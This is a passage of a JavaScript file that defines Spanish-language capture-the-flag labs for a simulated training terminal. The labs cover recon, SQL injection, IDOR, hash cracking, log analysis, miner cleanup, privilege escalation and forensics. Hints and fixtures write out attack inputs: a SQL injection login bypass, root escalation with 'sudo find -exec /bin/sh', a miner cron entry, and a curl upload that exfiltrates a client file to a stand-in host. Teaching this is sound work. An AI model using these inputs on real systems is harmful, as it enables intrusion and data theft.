// Laboratorios de la academia: escenarios para la terminal de práctica (js/term.js).
// Objetivos: { t, flag } bandera exacta · { t, answer: [...] } respuesta con "flag <respuesta>" · { t, check(S) } se cumple solo al hacerlo.
"use strict";
const AcademyLabs = (() => {
  const { machine, put } = Term;
  // aleatorio con semilla: los logs salen iguales cada vez
  const rng = seed => () => (seed = (seed * 1103515245 + 12345) & 0x7fffffff) / 0x7fffffff;
  const pick = (r, a) => a[Math.floor(r() * a.length)];
  const ev = (S, f) => S.events.some(f);
  const kali = (user = "carlos", ip = "10.10.0.5") => machine("kali", ip, { [user]: { pass: "apex", sudo: [] } });
  const flagRe = /APX\{[^}]+\}/;

  const L = {};

  // -------------------------------------------------------------- nivel 1
  L.primeros = {
    t: "primeros pasos", lv: "01", xp: 100,
    brief: "Estás en una máquina linux nueva. Alguien dejó dos banderas: una escondida en tu carpeta personal y otra en una carpeta del sistema. Usá ls, cd y cat.",
    world() {
      const k = kali();
      put(k.fs, "/home/carlos/bienvenida.txt", "hola carlos.\nen esta máquina hay dos banderas.\nla primera está escondida acá mismo, en tu carpeta (los archivos ocultos empiezan con punto).\nla segunda la dejó el administrador en /opt.\n", { owner: "carlos" });
      put(k.fs, "/home/carlos/documentos/lista.txt", "comprar yerba\nrenovar dominio\n", { owner: "carlos" });
      put(k.fs, "/home/carlos/.oculto/.nota", "bien ahí: encontraste lo oculto.\nAPX{ls_-la_ve_todo}\n", { owner: "carlos" });
      put(k.fs, "/opt/apex/leeme.txt", "el administrador estuvo acá.\nAPX{rutas_absolutas_ok}\n");
      return { hosts: { kali: k } };
    },
    start: { host: "kali", user: "carlos" },
    goals: [{ t: "encontrá la bandera oculta en tu carpeta", flag: "APX{ls_-la_ve_todo}" }, { t: "encontrá la bandera del administrador en /opt", flag: "APX{rutas_absolutas_ok}" }],
    hints: ["empezá con: cat bienvenida.txt", "ls no muestra los ocultos: probá ls -la", "cd .oculto y después ls -la otra vez", "la segunda: ls /opt, después ls /opt/apex"],
  };

  L.aguja = {
    t: "la aguja en el pajar", lv: "01", xp: 150,
    brief: "Un servidor tiene miles de líneas de log. Necesitás: la bandera escondida en algún log de /var/log/app, un archivo de backup olvidado (.bak) en algún lugar del disco, y cuántas veces la IP 45.137.21.9 aparece en el log de accesos.",
    world() {
      const k = kali("carlos", "10.10.0.5"); const r = rng(7);
      const ips = ["190.12.44.3", "181.45.2.90", "200.45.13.10", "152.170.8.21", "186.22.150.7", "45.137.21.9"];
      const paths = ["/", "/productos", "/carrito", "/login", "/api/stock", "/img/logo.png", "/contacto"];
      for (let f = 1; f <= 6; f++) {
        const lines = [];
        for (let i = 0; i < 400; i++) lines.push(`2025-12-${String(f + 2).padStart(2, "0")} ${String(Math.floor(r() * 24)).padStart(2, "0")}:${String(Math.floor(r() * 60)).padStart(2, "0")} ${pick(r, ["INFO", "INFO", "INFO", "WARN", "DEBUG"])} worker-${Math.floor(r() * 8)} ${pick(r, ["pedido procesado", "cache renovada", "stock sincronizado", "mail en cola", "sesión expirada", "reintento de pago"])} id=${Math.floor(r() * 99999)}`);
        if (f === 4) lines.splice(211, 0, "2025-12-06 03:17 WARN worker-3 token de depuración olvidado APX{grep_encuentra_todo}");
        put(k.fs, `/var/log/app/app-${f}.log`, lines.join("\n") + "\n");
      }
      const acc = []; let n = 0;
      for (let i = 0; i < 1500; i++) { const ip = r() < 0.2 ? "45.137.21.9" : pick(r, ips.slice(0, 5)); if (ip === "45.137.21.9") n++; acc.push(`${ip} - - [10/Dec/2025:${String(Math.floor(r() * 24)).padStart(2, "0")}:${String(Math.floor(r() * 60)).padStart(2, "0")}:12 -0300] "GET ${pick(r, paths)} HTTP/1.1" ${pick(r, [200, 200, 200, 304, 404, 302])} ${Math.floor(r() * 9000)}`); }
      put(k.fs, "/var/log/nginx/access.log", acc.join("\n") + "\n");
      put(k.fs, "/var/backups/sitio/config.php.bak", "<?php\n// backup viejo, borrar\n$db_pass = 'APX{find_name_bak}';\n");
      put(k.fs, "/home/carlos/tarea.txt", "1) bandera en /var/log/app (son 6 archivos, usá grep)\n2) hay un .bak en algún lado del disco (usá find)\n3) ¿cuántas líneas de /var/log/nginx/access.log son de 45.137.21.9? respondé: flag <número>\n", { owner: "carlos" });
      return { hosts: { kali: k }, state: { count: n } };
    },
    start: { host: "kali", user: "carlos" },
    goals: [
      { t: "bandera dentro de los logs de /var/log/app", flag: "APX{grep_encuentra_todo}" },
      { t: "bandera del archivo .bak olvidado", flag: "APX{find_name_bak}" },
      { t: "cuántas veces aparece 45.137.21.9 en access.log", answerFn: (S, v) => +v === S.state.count },
    ],
    hints: ["grep -r APX /var/log/app", "find / -name '*.bak' 2>/dev/null", "grep 45.137.21.9 /var/log/nginx/access.log | wc -l", "o: grep -c 45.137.21.9 /var/log/nginx/access.log"],
  };

  L.permisos = {
    t: "permisos", lv: "01", xp: 150,
    brief: "Tu clave SSH quedó con permisos que cualquiera puede leer, y el script de backup no se puede ejecutar. Arreglá los dos y ejecutá el script.",
    world() {
      const k = kali();
      put(k.fs, "/home/carlos/.ssh/id_ed25519", "-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQ (clave de laboratorio)\n-----END OPENSSH PRIVATE KEY-----\n", { owner: "carlos", mode: 0o644, dirOwner: "carlos", dirMode: 0o755 });
      k.fs.kids.get("home").kids.get("carlos").kids.get(".ssh").owner = "carlos";
      const sc = put(k.fs, "/home/carlos/scripts/backup.sh", "#!/bin/bash\n# copia la carpeta de proyectos\ntar czf /tmp/backup.tgz ~/proyectos\n", { owner: "carlos", mode: 0o644 });
      k.fs.kids.get("home").kids.get("carlos").kids.get("scripts").owner = "carlos";
      sc.run = S => { const key = S.hosts.kali.fs.kids.get("home").kids.get("carlos").kids.get(".ssh").kids.get("id_ed25519"); return (key.mode & 0o077) ? "backup.sh: abortado: tu clave ssh es legible por otros (arreglá sus permisos primero)" : "backup hecho en /tmp/backup.tgz\nAPX{chmod_bien_puesto}"; };
      return { hosts: { kali: k } };
    },
    start: { host: "kali", user: "carlos" },
    goals: [
      { t: "dejá ~/.ssh/id_ed25519 solo para vos (rw-------)", check: S => (Term.getNode(S.hosts.kali.fs, "/home/carlos/.ssh/id_ed25519")?.mode & 0o777) === 0o600 },
      { t: "hacé ejecutable ~/scripts/backup.sh", check: S => (Term.getNode(S.hosts.kali.fs, "/home/carlos/scripts/backup.sh")?.mode & 0o100) !== 0 },
      { t: "ejecutalo y conseguí la bandera", flag: "APX{chmod_bien_puesto}" },
    ],
    hints: ["ls -la ~/.ssh muestra los permisos actuales", "chmod 600 ~/.ssh/id_ed25519", "chmod u+x ~/scripts/backup.sh", "para ejecutarlo: cd ~/scripts y después ./backup.sh"],
  };

  // -------------------------------------------------------------- nivel 2
  L.dns = {
    t: "preguntas al dns", lv: "02", xp: 150,
    brief: "Investigá el dominio apex-lab.com.ar con dig: qué servidor recibe su correo, qué IP tiene la intranet, y una bandera que dejaron en un registro de texto.",
    world() {
      const k = kali();
      put(k.fs, "/home/carlos/preguntas.txt", "1) ¿qué servidor recibe el correo de apex-lab.com.ar? (registro MX) → flag <nombre>\n2) ¿qué IP tiene intranet.apex-lab.com.ar? → flag <ip>\n3) hay una bandera en un registro TXT del dominio\n4) extra: ¿el dominio tiene política DMARC? mirá _dmarc.apex-lab.com.ar\n", { owner: "carlos" });
      return {
        hosts: { kali: k },
        dns: { "apex-lab.com.ar": "10.10.0.20", "www.apex-lab.com.ar": "10.10.0.20", "intranet.apex-lab.com.ar": "10.10.0.31", "mail.apex-lab.com.ar": "10.10.0.25" },
        mx: { "apex-lab.com.ar": ["10 mail.apex-lab.com.ar."] },
        txt: { "apex-lab.com.ar": ["v=spf1 mx include:_spf.google.com -all", "google-site-verification=lab123", "APX{los_txt_cuentan_cosas}"], "_dmarc.apex-lab.com.ar": ["v=DMARC1; p=reject; rua=mailto:dmarc@apex-lab.com.ar"] },
      };
    },
    goals: [
      { t: "servidor de correo (MX)", answer: ["mail.apex-lab.com.ar", "mail.apex-lab.com.ar."] },
      { t: "IP de la intranet", answer: ["10.10.0.31"] },
      { t: "bandera en un registro TXT", flag: "APX{los_txt_cuentan_cosas}" },
    ],
    hints: ["dig apex-lab.com.ar MX", "dig intranet.apex-lab.com.ar +short", "dig apex-lab.com.ar TXT"],
  };

  L.http = {
    t: "mirar una web por dentro", lv: "02", xp: 150,
    brief: "La tienda http://tienda.lab parece normal en el navegador. Con curl mirá sus cabeceras (una revela una versión vieja y otra esconde una bandera) y revisá su robots.txt.",
    world() {
      const k = kali(); const w = machine("tienda", "10.10.0.20", { web: { pass: "x" } }, { ports: [{ p: 80, svc: "http", ver: "nginx 1.24.0" }] });
      w.web = req => {
        const h = { "x-powered-by": "PHP/5.6.40", "x-debug-token": "APX{las_cabeceras_hablan}" };
        if (req.path === "/robots.txt") return { status: 200, headers: { "content-type": "text/plain" }, body: "User-agent: *\nDisallow: /panel-viejo/\nDisallow: /carrito\n" };
        if (req.path.startsWith("/panel-viejo")) return { status: 200, headers: h, body: "<h1>panel de administración (versión 2019)</h1>\n<!-- TODO: sacar esto de producción · APX{robots_no_es_seguridad} -->\n" };
        if (req.path === "/") return { status: 200, headers: h, body: "<html><title>Tienda</title><h1>bienvenidos a la tienda</h1><a href=/productos>productos</a></html>\n" };
        return { status: 404, headers: h, body: "<h1>404</h1>\n" };
      };
      put(k.fs, "/home/carlos/tarea.txt", "1) curl -i http://tienda.lab y mirá las cabeceras\n2) ¿qué versión de PHP revela? → flag <versión>\n3) ¿qué esconde robots.txt?\n", { owner: "carlos" });
      return { hosts: { kali: k, tienda: w }, dns: { "tienda.lab": "10.10.0.20" } };
    },
    goals: [
      { t: "bandera en una cabecera", flag: "APX{las_cabeceras_hablan}" },
      { t: "versión de PHP que revela", answer: ["5.6.40", "php/5.6.40"] },
      { t: "bandera en la ruta que oculta robots.txt", flag: "APX{robots_no_es_seguridad}" },
    ],
    hints: ["curl -i http://tienda.lab muestra cabeceras y cuerpo", "curl http://tienda.lab/robots.txt", "curl http://tienda.lab/panel-viejo/ (mirá los comentarios del html)"],
  };

  L.nmap = {
    t: "mapa de la red", lv: "02", xp: 200,
    brief: "Te autorizaron a revisar la red 10.10.0.0/24. Descubrí cuántos equipos hay, cuál tiene telnet abierto (un servicio sin cifrar que no debería existir) y encontrá el servicio escondido en un puerto alto.",
    world() {
      const k = kali();
      const H = (n, ip, ports, web) => { const m = machine(n, ip, { admin: { pass: "Zx!" + n } }, { ports }); m.web = web || null; return m; };
      const hosts = {
        kali: k,
        router: H("router", "10.10.0.1", [{ p: 53, svc: "domain", ver: "dnsmasq 2.89" }, { p: 80, svc: "http", ver: "lighttpd 1.4" }]),
        web: H("web", "10.10.0.20", [{ p: 22, svc: "ssh", ver: "OpenSSH 9.2p1" }, { p: 80, svc: "http", ver: "nginx 1.24.0" }, { p: 443, svc: "https", ver: "nginx 1.24.0" }], () => ({ status: 200, body: "<h1>web corporativa</h1>\n" })),
        db: H("db", "10.10.0.30", [{ p: 22, svc: "ssh", ver: "OpenSSH 9.2p1" }, { p: 3306, svc: "mysql", ver: "MySQL 8.0.36" }]),
        camara: H("camara-ip", "10.10.0.44", [{ p: 23, svc: "telnet", ver: "BusyBox telnetd" }, { p: 80, svc: "http", ver: "GoAhead WebServer" }, { p: 554, svc: "rtsp", ver: "" }]),
        backup: H("backup", "10.10.0.50", [{ p: 22, svc: "ssh", ver: "OpenSSH 8.4p1" }, { p: 31337, svc: "http", ver: "Python SimpleHTTP 0.6", hidden: true }],
          req => req.port === 31337 ? { status: 200, body: "servicio de pruebas olvidado\nAPX{nmap_p_guion_ve_todo}\n" } : null),
      };
      return { hosts, dns: { "router.lab": "10.10.0.1", "web.lab": "10.10.0.20", "db.lab": "10.10.0.30", "camara.lab": "10.10.0.44", "backup.lab": "10.10.0.50" } };
    },
    goals: [
      { t: "cuántos equipos responden en la red (contando el tuyo)", answer: ["6"] },
      { t: "IP del equipo con telnet abierto", answer: ["10.10.0.44"] },
      { t: "bandera del servicio en un puerto alto", flag: "APX{nmap_p_guion_ve_todo}" },
    ],
    hints: ["nmap -sn 10.10.0.0/24 lista los equipos vivos", "escaneá cada uno: nmap -sV 10.10.0.44", "el de backup parece tener solo ssh… probá nmap -p- 10.10.0.50", "curl http://10.10.0.50:31337"],
  };

  // -------------------------------------------------------------- nivel 3
  L.capas = {
    t: "capas de codificación", lv: "03", xp: 150,
    brief: "Interceptaron un mensaje de un malware. Está codificado en varias capas (base64 y hexadecimal). Ninguna tiene clave: pelalas una por una.",
    world() {
      const k = kali(); const { b64e } = Term;
      const flag = "APX{codificar_no_es_cifrar}";
      const hex = [...new TextEncoder().encode(b64e(flag))].map(x => x.toString(16).padStart(2, "0")).join("");
      put(k.fs, "/home/carlos/mensaje.txt", b64e(hex) + "\n", { owner: "carlos" });
      put(k.fs, "/home/carlos/config.ini", "[db]\nuser=app\n; la contraseña está 'protegida'\npass=QWNjZXNvQmFzZTY0IQ==\n", { owner: "carlos" });
      return { hosts: { kali: k } };
    },
    goals: [{ t: "decodificá mensaje.txt hasta la bandera", flag: "APX{codificar_no_es_cifrar}" }, { t: "¿qué contraseña 'protege' config.ini?", answer: ["AccesoBase64!"] }],
    hints: ["base64 -d mensaje.txt", "lo que sale son pares de 0-9 a-f: es hexadecimal. xxd -r -p lo vuelve a texto", "base64 -d mensaje.txt | xxd -r -p | base64 -d", "echo QWNjZXNvQmFzZTY0IQ== | base64 -d"],
  };

  L.hashes = {
    t: "romper hashes débiles", lv: "03", xp: 200,
    brief: "Recuperaste una tabla de usuarios con contraseñas en MD5 sin sal. Usá john con el diccionario para ver cuáles caen. Después, verificá cuál de los dos instaladores descargados fue alterado.",
    async prepare(world) {
      const { md5, sha256 } = Term;
      const users = [["ana", "river"], ["beto", "dragon"], ["admin", "Password1"], ["sofia", "K9#vL2!qTz7m$wR4"]];
      put(world.hosts.kali.fs, "/home/carlos/hashes.txt", users.map(([u, p]) => `${u}:${md5(p)}`).join("\n") + "\n", { owner: "carlos" });
      const a = "MZ instalador apex 1.0 (original)", b = "MZ instalador apex 1.0 (con algo agregado)";
      put(world.hosts.kali.fs, "/home/carlos/descargas/apex-setup-a.exe", a, { owner: "carlos" });
      put(world.hosts.kali.fs, "/home/carlos/descargas/apex-setup-b.exe", b, { owner: "carlos" });
      put(world.hosts.kali.fs, "/home/carlos/descargas/SHA256SUMS", `${await sha256(a)}  apex-setup.exe\n`, { owner: "carlos" });
    },
    world() { return { hosts: { kali: kali() } }; },
    goals: [
      { t: "descifrá al menos 3 contraseñas con john", check: S => (S.state.cracked || []).length >= 3 },
      { t: "¿cuál es la contraseña de admin?", answer: ["Password1"] },
      { t: "¿qué instalador NO coincide con el SHA256 publicado? (a o b)", answer: ["b", "apex-setup-b.exe"] },
    ],
    hints: ["hashid y un hash de hashes.txt te dice qué tipo es (32 caracteres = md5)", "john --wordlist=/usr/share/wordlists/mini.txt hashes.txt", "la de sofía no cae: es larga y aleatoria. ese es el punto", "cd descargas; sha256sum *.exe; cat SHA256SUMS"],
  };

  // -------------------------------------------------------------- nivel 4
  L.login = {
    t: "inyección sql en un login", lv: "04", xp: 250,
    brief: "El portal http://portal.lab tiene un login que arma la consulta SQL pegando texto. Primero provocá un error de SQL (eso confirma la falla) y después entrá como admin sin saber su contraseña.",
    world() {
      const k = kali(); const w = machine("portal", "10.10.0.60", { web: { pass: "x" } }, { ports: [{ p: 80, svc: "http", ver: "Apache 2.4.57" }] });
      const users = { admin: "s3cr3t0-que-no-sabes", carlos: "apex" };
      w.web = (req, S) => {
        if (req.path === "/" || (req.path === "/login" && req.method === "GET")) return { status: 200, body: "<h1>portal de empleados</h1>\n<form method=POST action=/login>\n  usuario: <input name=user>  clave: <input name=pass>\n</form>\n<!-- curl -d \"user=...&pass=...\" http://portal.lab/login -->\n" };
        if (req.path !== "/login") return null;
        const u = req.form.get("user") || "", p = req.form.get("pass") || "";
        const q = `SELECT * FROM usuarios WHERE user='${u}' AND pass='${p}'`;
        const live = q.replace(/(--|#).*$/s, "");
        if ((live.match(/'/g) || []).length % 2) { S.state.sqlerr = true; return { status: 500, body: `Error: You have an error in your SQL syntax near '${p || u}'\nconsulta: ${q}\n` }; }
        let who = null;
        if (/'\s*or\s*'?1'?\s*=\s*'?1/i.test(live) || /\bor\s+1\s*=\s*1/i.test(live)) who = "admin";
        else { const m = live.match(/user='([^']*)'/); const hasPass = /AND pass='([^']*)'/.exec(live); if (m && users[m[1]] && (!hasPass || hasPass[1] === users[m[1]])) who = m[1]; }
        if (!who) return { status: 401, body: "usuario o contraseña incorrectos\n" };
        return { status: 200, headers: { "set-cookie": "sesion=" + who + "; HttpOnly" }, body: who === "admin" ? `bienvenido, admin\nconsulta ejecutada: ${q}\nAPX{la_comilla_rompe_todo}\n` : `bienvenido, ${who}. no sos admin.\n` };
      };
      return { hosts: { kali: k, portal: w }, dns: { "portal.lab": "10.10.0.60" } };
    },
    goals: [
      { t: "provocá un error de SQL", check: S => !!S.state.sqlerr },
      { t: "entrá como admin y conseguí la bandera", flag: "APX{la_comilla_rompe_todo}" },
    ],
    hints: ["curl http://portal.lab/login muestra el formulario", "probá un usuario con una comilla: curl -d \"user=admin'&pass=x\" http://portal.lab/login", "la consulta queda user='admin'' … usá -- para comentar el resto", "curl -d \"user=admin' -- &pass=x\" http://portal.lab/login"],
  };

  L.idor = {
    t: "facturas ajenas (idor)", lv: "04", xp: 200,
    brief: "Tenés cuenta en el sistema de facturación http://facturas.lab. Tu sesión es la cookie sesion=c4rl0s y tu factura es la 1043. Comprobá si el sistema te deja ver facturas de otros.",
    world() {
      const k = kali(); const w = machine("facturas", "10.10.0.70", { web: { pass: "x" } }, { ports: [{ p: 80, svc: "http", ver: "Express" }] });
      const owners = { 1001: "dirección", 1002: "proveedor-norte", 1043: "carlos" };
      w.web = (req, S) => {
        const m = req.path.match(/^\/api\/facturas\/(\d+)$/);
        if (!/sesion=c4rl0s/.test(req.headers.cookie || "")) return { status: 401, headers: { "content-type": "application/json" }, body: '{"error":"sin sesión: mandá tu cookie con -b"}\n' };
        if (req.path === "/api/facturas") return { status: 200, headers: { "content-type": "application/json" }, body: '[{"id":1043,"monto":18500,"cliente":"carlos"}]\n' };
        if (!m) return null;
        const id = +m[1]; S.state.ids = new Set([...(S.state.ids || []), id]);
        if (id < 1001 || id > 1043) return { status: 404, headers: { "content-type": "application/json" }, body: '{"error":"no existe"}\n' };
        const owner = owners[id] || "cliente-" + id;
        if (id !== 1043) S.state.other = true;
        return { status: 200, headers: { "content-type": "application/json" }, body: JSON.stringify({ id, cliente: owner, monto: 1000 + (id * 37) % 90000, ...(id === 1001 ? { nota: "APX{autorizar_cada_pedido}" } : {}) }) + "\n" };
      };
      return { hosts: { kali: k, facturas: w }, dns: { "facturas.lab": "10.10.0.70" } };
    },
    goals: [
      { t: "mirá tu factura (1043)", check: S => (S.state.ids || new Set()).has(1043) },
      { t: "mirá una factura que no es tuya", check: S => !!S.state.other },
      { t: "la primera factura del sistema tiene una bandera", flag: "APX{autorizar_cada_pedido}" },
    ],
    hints: ["curl -b 'sesion=c4rl0s' http://facturas.lab/api/facturas", "curl -b 'sesion=c4rl0s' http://facturas.lab/api/facturas/1043", "cambiá el número: 1042, 1041…", "los ids son correlativos; la primera es la 1001"],
  };

  // -------------------------------------------------------------- nivel 5
  L.fuerza = {
    t: "fuerza bruta en ssh", lv: "05", xp: 250,
    brief: "Sos analista en web01. Anoche hubo actividad rara en SSH. Analizá /var/log/auth.log: ¿qué IP logró entrar después de intentar muchas veces y con qué usuario? Después bloqueala con el firewall (tenés sudo para ufw).",
    world() {
      const r = rng(42);
      const m = machine("web01", "10.10.0.20", { analista: { pass: "turno-noche", sudo: [{ cmd: "/usr/sbin/ufw", nopass: true }, { cmd: "ufw", nopass: true }] }, deploy: { pass: "verano2024" } }, { ports: [{ p: 22, svc: "ssh" }, { p: 80, svc: "http" }] });
      const L2 = []; let pid = 2100;
      const t = (h, mi, s) => `Dec 10 ${String(h).padStart(2, "0")}:${String(mi).padStart(2, "0")}:${String(s).padStart(2, "0")}`;
      for (let i = 0; i < 60; i++) { const h = Math.floor(r() * 24); L2.push([h * 3600 + Math.floor(r() * 3600), `web01 sshd[${pid++}]: Accepted publickey for analista from 10.10.0.5 port ${40000 + Math.floor(r() * 9999)} ssh2`]); }
      for (let i = 0; i < 40; i++) L2.push([1 * 3600 + i * 7, `web01 sshd[${pid++}]: Failed password for invalid user ${pick(r, ["oracle", "test", "pi", "ubuntu", "ftpuser"])} from 185.220.101.7 port ${50000 + i} ssh2`]);
      const users = ["root", "admin", "root", "deploy", "root", "postgres", "deploy", "www"];
      for (let i = 0; i < 320; i++) { const u = users[i % users.length]; L2.push([3 * 3600 + 14 * 60 + i, `web01 sshd[${pid++}]: Failed password for ${u === "admin" || u === "www" ? "invalid user " : ""}${u} from 45.137.21.9 port ${51000 + i} ssh2`]); }
      L2.push([3 * 3600 + 20 * 60 + 51, `web01 sshd[${pid++}]: Accepted password for deploy from 45.137.21.9 port 52011 ssh2`]);
      L2.push([3 * 3600 + 22 * 60 + 3, `web01 sudo:   deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/sbin/useradd -m soporte2`]);
      for (let i = 0; i < 30; i++) L2.push([Math.floor(r() * 86400), `web01 CRON[${pid++}]: pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)`]);
      L2.sort((a, b) => a[0] - b[0]);
      put(m.fs, "/var/log/auth.log", L2.map(([s, l]) => `${t(Math.floor(s / 3600), Math.floor(s / 60) % 60, s % 60)} ${l}`).join("\n") + "\n", { mode: 0o640, group: "adm" });
      m.users.analista.groups = ["adm"];
      put(m.fs, "/home/analista/ticket.txt", "INC-2291 · actividad ssh anómala en web01\n1) ¿qué IP entró después de la fuerza bruta? → flag <ip>\n2) ¿con qué usuario? → flag <usuario>\n3) bloqueala: sudo ufw deny from <ip>\nextra: ¿hizo algo después de entrar?\n", { owner: "analista" });
      return { hosts: { web01: m } };
    },
    start: { host: "web01", user: "analista" },
    goals: [
      { t: "IP atacante que logró entrar", answer: ["45.137.21.9"] },
      { t: "usuario comprometido", answer: ["deploy"] },
      { t: "bloqueá esa IP con ufw", check: S => S.hosts.web01.fw.some(r => r.action === "deny" && r.from === "45.137.21.9") },
    ],
    hints: ["grep Failed /var/log/auth.log | wc -l da una idea del volumen", "¿qué IPs fallan más? grep Failed /var/log/auth.log | awk '{print $(NF-3)}' | sort | uniq -c | sort -nr", "grep Accepted /var/log/auth.log | grep -v 10.10.0.5", "sudo ufw deny from 45.137.21.9 · y mirá qué hizo: grep deploy /var/log/auth.log | tail"],
  };

  L.minero = {
    t: "respuesta: el minero", lv: "05", xp: 300,
    brief: "El servidor srv-app anda lentísimo. Sospechan de un minero de criptomonedas. Encontralo, guardá su huella (sha256 del binario) para el informe, frenalo, quitale la persistencia y borralo. Tu usuario es admin y su contraseña para sudo es Inc1dente!",
    world() {
      const m = machine("srv-app", "10.10.0.40", { admin: { pass: "Inc1dente!", sudo: [{ cmd: "ALL" }] } }, {
        procs: [
          { pid: 1, user: "root", cpu: 0.0, cmd: "/sbin/init" }, { pid: 412, user: "root", cpu: 0.1, cmd: "/usr/sbin/sshd -D" },
          { pid: 733, user: "www-data", cpu: 1.2, cmd: "nginx: worker process" }, { pid: 980, user: "postgres", cpu: 0.8, cmd: "postgres: main" },
          { pid: 31337, user: "www-data", cpu: 98.7, mem: 4.1, cmd: "/tmp/.x/kworkerds -o pool.minexmr-lab.net:443 -u 4AbC…" },
          { pid: 1201, user: "admin", cpu: 0.0, cmd: "-bash" },
        ],
        cron: { "www-data": ["*/5 * * * * /tmp/.x/kworkerds -o pool.minexmr-lab.net:443 >/dev/null 2>&1"] },
      });
      const bin = "\x7fELF\x02\x01\x01\x00xmrig 6.21 · minero · pool.minexmr-lab.net · donate-level 0";
      put(m.fs, "/tmp/.x/kworkerds", bin, { owner: "www-data", mode: 0o755, dirOwner: "www-data" });
      put(m.fs, "/home/admin/ticket.txt", "INC-2304 · srv-app al 100% de CPU\n1) encontrá el proceso (ps aux)\n2) ANTES de borrar nada: sha256sum del binario → flag <hash>\n3) matalo (sudo kill <pid>)\n4) persistencia: sudo crontab -u www-data -l / -r\n5) borrá la carpeta del minero\n", { owner: "admin" });
      return { hosts: { srv: m }, state: { bin } };
    },
    start: { host: "srv", user: "admin" },
    goals: [
      { t: "huella sha256 del binario", answerFn: async (S, v) => v.toLowerCase() === await Term.sha256(S.state.bin) },
      { t: "matá el proceso", check: S => !S.hosts.srv.procs.some(p => p.pid === 31337) },
      { t: "quitá la tarea programada", check: S => !(S.hosts.srv.cron["www-data"] || []).length },
      { t: "borrá el binario", check: S => !Term.getNode(S.hosts.srv.fs, "/tmp/.x/kworkerds") },
    ],
    hints: ["ps aux y buscá el que usa casi toda la CPU", "sha256sum /tmp/.x/kworkerds (copiá el hash y: flag <hash>)", "sudo kill 31337 (te pide la contraseña: Inc1dente!)", "sudo crontab -u www-data -l, después sudo crontab -u www-data -r, y sudo rm -rf /tmp/.x"],
  };

  // -------------------------------------------------------------- nivel 6
  L.maquina = {
    t: "máquina completa: de cero a root", lv: "06", xp: 400,
    brief: "Tenés autorización para atacar la máquina dev.lab (10.10.0.80). Objetivo: la bandera de usuario (user.txt) y la de root (root.txt). Reconocé, enumerá, entrá y escalá.",
    world() {
      const k = kali();
      const d = machine("dev", "10.10.0.80", { devops: { pass: "Lancha2024!", sudo: [{ cmd: "/usr/bin/find", nopass: true }] } }, { ports: [{ p: 22, svc: "ssh", ver: "OpenSSH 8.9p1 Ubuntu" }, { p: 80, svc: "http", ver: "Apache httpd 2.4.52" }] });
      d.web = req => {
        if (req.path === "/robots.txt") return { status: 200, headers: { "content-type": "text/plain" }, body: "User-agent: *\nDisallow: /backup/\n" };
        if (req.path === "/backup" || req.path === "/backup/") return { status: 200, body: "<h1>Index of /backup</h1>\n<a href=config.php.bak>config.php.bak</a>  2.1K\n<a href=fotos.zip>fotos.zip</a>  12M\n" };
        if (req.path === "/backup/config.php.bak") return { status: 200, headers: { "content-type": "text/plain" }, body: "<?php\n// config de desarrollo\ndefine('DB_HOST', 'localhost');\ndefine('DB_USER', 'devops');\ndefine('DB_PASS', 'Lancha2024!');   // misma que la de ssh, cambiar!!\n" };
        if (req.path === "/") return { status: 200, body: "<h1>dev.lab</h1>\n<p>sitio en construcción</p>\n" };
        return { status: 404, body: "Not Found\n" };
      };
      put(d.fs, "/home/devops/user.txt", "APX{credenciales_en_backups}\n", { owner: "devops", mode: 0o600 });
      put(d.fs, "/home/devops/notas.txt", "acordarme: pedirle a sistemas que saque el permiso de sudo con find\n", { owner: "devops" });
      put(d.fs, "/root/root.txt", "APX{sudo_find_es_root}\n", { mode: 0o600 });
      put(d.fs, "/var/www/html/index.php", "<?php echo 'dev.lab'; ?>\n");
      return { hosts: { kali: k, dev: d }, dns: { "dev.lab": "10.10.0.80" } };
    },
    start: { host: "kali", user: "carlos" },
    goals: [
      { t: "descubrí los servicios de dev.lab", check: S => ev(S, e => e.t === "scan" && e.host === "dev") },
      { t: "conseguí credenciales", check: S => ev(S, e => e.t === "http" && /config\.php\.bak/.test(e.req.path)) },
      { t: "bandera de usuario", flag: "APX{credenciales_en_backups}" },
      { t: "bandera de root", flag: "APX{sudo_find_es_root}" },
    ],
    hints: ["nmap -sV dev.lab", "es una web: curl http://dev.lab/robots.txt", "curl http://dev.lab/backup/ y después el .bak", "ssh devops@dev.lab con la contraseña del backup; cat user.txt", "sudo -l … find corre como root: sudo find . -exec /bin/sh \\; y cat /root/root.txt"],
  };

  // -------------------------------------------------------------- nivel 7
  L.forense = {
    t: "forense: el caso 117", lv: "07", xp: 300,
    brief: "Te entregan la evidencia del caso 117 en ~/caso-117. Verificá cuál de las dos copias de la imagen coincide con el hash tomado al adquirirla, y reconstruí qué hizo el atacante: qué usuario creó y qué archivo se llevó.",
    async prepare(world) {
      const fs = world.hosts.kali.fs; const img = "imagen de disco del servidor srv-files (adquirida 11/12 09:40)";
      put(fs, "/home/carlos/caso-117/copia-a.dd", img + " ", { owner: "carlos" });
      put(fs, "/home/carlos/caso-117/copia-b.dd", img, { owner: "carlos" });
      put(fs, "/home/carlos/caso-117/adquisicion.txt", `caso 117 · srv-files\nadquirió: L. Benítez · 11/12 09:40\nsha256 de la imagen: ${await Term.sha256(img)}\ncustodia: sobre lacrado 0091\n`, { owner: "carlos" });
    },
    world() {
      const k = kali();
      put(k.fs, "/home/carlos/caso-117/logs/auth.log", [
        "Dec 11 02:58:11 srv-files sshd[812]: Accepted password for soporte from 91.203.5.14 port 40112 ssh2",
        "Dec 11 03:01:40 srv-files sudo: soporte : TTY=pts/0 ; PWD=/home/soporte ; USER=root ; COMMAND=/usr/sbin/useradd -m -s /bin/bash backup-svc",
        "Dec 11 03:02:05 srv-files sudo: soporte : TTY=pts/0 ; PWD=/home/soporte ; USER=root ; COMMAND=/usr/sbin/usermod -aG sudo backup-svc",
        "Dec 11 03:15:33 srv-files sshd[901]: Accepted password for backup-svc from 91.203.5.14 port 40388 ssh2",
        "Dec 11 07:30:02 srv-files sshd[1203]: Accepted publickey for operador from 10.0.0.12 port 51122 ssh2",
      ].join("\n") + "\n", { owner: "carlos" });
      put(k.fs, "/home/carlos/caso-117/logs/bash_history-backup-svc", "ls /srv/compartido\ncd /srv/compartido/ventas\nls -la\nzip -r /tmp/v.zip clientes-2025.xlsx\ncurl -T /tmp/v.zip https://transfer.lab/up\nrm /tmp/v.zip\nhistory -c\n", { owner: "carlos" });
